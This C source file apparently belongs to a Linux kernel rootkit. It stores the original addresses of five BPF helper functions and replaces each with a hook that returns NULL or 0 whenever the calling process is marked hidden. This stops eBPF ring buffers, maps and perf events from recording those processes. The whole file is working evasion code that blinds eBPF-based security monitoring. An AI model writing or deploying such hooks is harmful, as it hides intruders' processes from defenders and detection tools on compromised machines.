#include <linux/module.h>
#include <linux/sched.h>
#include <linux/pid.h>
#include <linux/bpf.h>

#include "sys_hooks.h"

void *(*orig_bpf_ringbuf_reserve)(struct bpf_map *map, u64 size, u64 flags);
int (*orig_bpf_ringbuf_output)(struct bpf_map *map, void *data, u64 size, u64 flags);
void *(*orig_bpf_map_lookup_elem)(struct bpf_map *map, void *key);
int (*orig_bpf_map_update_elem)(struct bpf_map *map, void *key, void *value, u64 flags);
u64 (*orig_bpf_perf_event_output)(u64, u64, u64, u64, u64);

void *hooked_bpf_ringbuf_reserve(struct bpf_map *map, u64 size, u64 flags)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return NULL;
	return orig_bpf_ringbuf_reserve(map, size, flags);
}

int hooked_bpf_ringbuf_output(struct bpf_map *map, void *data, u64 size, u64 flags)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return 0;
	return orig_bpf_ringbuf_output(map, data, size, flags);
}

void *hooked_bpf_map_lookup_elem(struct bpf_map *map, void *key)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return NULL;
	return orig_bpf_map_lookup_elem(map, key);
}

int hooked_bpf_map_update_elem(struct bpf_map *map, void *key, void *value, u64 flags)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return 0;
	return orig_bpf_map_update_elem(map, key, value, flags);
}

u64 hooked_bpf_perf_event_output(u64 r1, u64 r2, u64 r3, u64 r4, u64 r5)
{
	if (pid_is_hidden(task_tgid_vnr(current)))
		return 0;
	return orig_bpf_perf_event_output(r1, r2, r3, r4, r5);
}
